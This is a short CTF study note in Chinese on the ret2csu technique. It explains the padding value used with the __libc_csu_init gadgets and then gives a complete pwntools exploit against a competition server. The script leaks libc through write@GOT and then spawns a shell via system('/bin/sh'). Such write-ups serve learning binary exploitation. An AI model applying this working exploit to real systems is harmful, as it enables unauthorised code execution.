

# 这里的csu_init利用方法是纯粹的利用，并没有涉及到栈迁移

这里为什么前面会有一个extra

`payload = p64(extra) + p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)`

这是因为有一个add rsp, 0x8
![Pasted image 20260806113350.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260806113350.png>)

为了抵消这里造成的栈减少，所以要用一个垃圾值
后面的csu_args(0,0,0,0,0,0,0)是为了维持栈平衡

# exp

```python
from pwn import *
context.log_level='debug'

p=remote("114abaa5b5e136d35b0d02c7.tcp-ctf2.dasctf.com", 9999, ssl=True)
# p=process('./d')
e=ELF('./d')

write_got = e.got["write"]
read_got = e.got["read"]

padding = 0x80+8
csu1 = 0x4006A6
csu2 = 0x400690
ret = 0x400648
main_addr = 0x40061A

def csu_args(extra,rbx,rbp,r12,r13,r14,r15):
    payload = p64(extra) + p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    return payload

payload = b'A'*padding + p64(csu1) + csu_args(0,0,1,write_got,8,write_got,1) + p64(csu2) + csu_args(0,0,0,0,0,0,0) + p64(main_addr)

p.sendafter(b'Input:\n',payload)

leak = u64(p.recv(8))
print(hex(leak))

payload = b'A'*padding+p64(0x00000000004006b3)+p64(leak-0x0f72b0+0x18cd57)+p64(leak-0x0f72b0+0x045390)
p.sendafter(b'Input:\n',payload)

p.interactive()

```